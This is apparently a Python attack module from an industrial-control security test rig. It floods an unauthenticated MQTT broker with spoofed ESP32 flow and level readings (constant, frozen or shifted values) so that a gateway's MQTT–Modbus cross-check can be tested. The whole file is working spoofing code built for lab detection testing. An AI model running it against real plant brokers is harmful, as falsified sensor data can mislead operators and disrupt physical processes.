"""Kablosuz (MQTT) saldırısı: sahte sensör değeri yayını. YALNIZ izole test düzeneğinde.

Saldırgan, ESP32 sensörlerinin konusuna sahte değerler basarak gerçek ölçümün üstüne
yazmaya çalışır (MQTT'de kimlik doğrulama yoksa herkes her konuya yayın yapabilir):

  * akis_sabit : pompa kapalıyken bile yüksek akış yayınlar -> fizik tutarsızlığı
  * seviye_dondur : seviyeyi sabit bir değerde dondurur -> kablolu ölçümden sapar
  * seviye_kaydir : seviyeyi gerçekten uzağa kaydırır

Ağ geçidi bunu MQTT–Modbus çapraz kontrolüyle yakalar (gateway/kablosuz.py).

    python -m saldiri.kablosuz --tur akis_sabit --sure 15
"""
from __future__ import annotations

import argparse
import random
import time

import paho.mqtt.client as mqtt

from ortak import mqtt_ortak as M

TURLER = ["akis_sabit", "seviye_dondur", "seviye_kaydir"]


def main() -> None:
    a = argparse.ArgumentParser()
    a.add_argument("--tur", choices=TURLER, default="akis_sabit")
    a.add_argument("--broker", default=M.BROKER)
    a.add_argument("--port", type=int, default=M.PORT)
    a.add_argument("--hz", type=float, default=2.0)
    a.add_argument("--sure", type=float, default=15)
    a.add_argument("--deger", type=float, help="sahte değer (tür için varsayılan var)")
    a.add_argument("--tohum", type=int)
    p = a.parse_args()

    r = random.Random(p.tohum)
    istemci = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
    istemci.connect(p.broker, p.port)
    istemci.loop_start()

    son = time.monotonic() + p.sure
    print(f"mqtt saldirisi: {p.tur} -> {p.broker}:{p.port}", flush=True)
    try:
        while time.monotonic() < son:
            if p.tur == "akis_sabit":
                deger = p.deger if p.deger is not None else 25.0
                istemci.publish(M.T_AKIS, M.olustur("akis", deger + r.uniform(-1, 1)))
            elif p.tur == "seviye_dondur":
                deger = p.deger if p.deger is not None else 50.0
                istemci.publish(M.T_SEVIYE, M.olustur("seviye", deger))
            else:  # seviye_kaydir
                deger = p.deger if p.deger is not None else 10.0
                istemci.publish(M.T_SEVIYE, M.olustur("seviye", deger + r.uniform(-1, 1)))
            time.sleep(1.0 / p.hz)
    except KeyboardInterrupt:
        pass
    finally:
        istemci.loop_stop()
        istemci.disconnect()


if __name__ == "__main__":
    main()
